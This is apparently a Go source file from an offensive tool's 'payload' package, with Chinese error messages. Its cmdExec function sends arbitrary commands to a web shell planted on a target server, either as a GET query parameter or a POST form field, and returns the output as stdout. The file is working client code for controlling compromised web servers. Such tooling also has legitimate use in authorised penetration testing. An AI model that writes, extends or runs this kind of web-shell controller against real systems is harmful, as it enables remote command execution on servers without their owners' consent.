package payload

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	"logos/internal/model"
)

// probeNonce returns a random token used by harmless echo probes.
func probeNonce() string {
	b := make([]byte, 6)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("%x", time.Now().UnixNano())
	}
	return "LGS_" + hex.EncodeToString(b)
}

// cmdExec sends a raw command through a generic command shell: either
// GET ?param=<command> or POST form param=<command>, and returns the raw
// response body as stdout.
func (c *Client) cmdExec(ctx context.Context, method, command string) (model.ExecResult, error) {
	ctx, cancel := c.withTimeout(ctx)
	defer cancel()

	target := c.sess.URL
	var body io.Reader
	contentType := ""
	if method == http.MethodGet {
		u, err := url.Parse(target)
		if err != nil {
			return model.ExecResult{}, fmt.Errorf("解析 URL 失败: %w", err)
		}
		q := u.Query()
		q.Set(c.sess.Param, command)
		u.RawQuery = q.Encode()
		target = u.String()
	} else {
		form := url.Values{}
		form.Set(c.sess.Param, command)
		body = strings.NewReader(form.Encode())
		contentType = "application/x-www-form-urlencoded"
	}

	req, err := http.NewRequestWithContext(ctx, method, target, body)
	if err != nil {
		return model.ExecResult{}, fmt.Errorf("构造请求失败: %w", err)
	}
	req.Header.Set("User-Agent", c.ua)
	for k, v := range c.sess.Headers {
		req.Header.Set(k, v)
	}
	if contentType != "" {
		req.Header.Set("Content-Type", contentType)
	}

	resp, err := c.http.Do(req)
	if err != nil {
		if errors.Is(err, context.DeadlineExceeded) || errors.Is(ctx.Err(), context.DeadlineExceeded) {
			if c.timeout > 0 {
				return model.ExecResult{}, fmt.Errorf("请求超时（%s）: %w", c.timeout, err)
			}
			return model.ExecResult{}, fmt.Errorf("请求超时: %w", err)
		}
		if errors.Is(err, context.Canceled) || errors.Is(ctx.Err(), context.Canceled) {
			return model.ExecResult{}, fmt.Errorf("请求已取消: %w", err)
		}
		return model.ExecResult{}, fmt.Errorf("请求发送失败: %w", err)
	}
	defer resp.Body.Close()

	data, err := io.ReadAll(io.LimitReader(resp.Body, maxResponseBytes+1))
	if err != nil {
		return model.ExecResult{}, fmt.Errorf("读取响应失败: %w", err)
	}
	if len(data) > maxResponseBytes {
		return model.ExecResult{}, fmt.Errorf("响应体超过上限 %d MB", maxResponseBytes>>20)
	}
	if resp.StatusCode != http.StatusOK {
		return model.ExecResult{}, fmt.Errorf("目标返回 HTTP %d: %s", resp.StatusCode, bodySnippet(data))
	}
	// Generic command shells only return stdout; exit code is unavailable.
	return model.ExecResult{Stdout: string(data), Stderr: "", ExitCode: -1}, nil
}
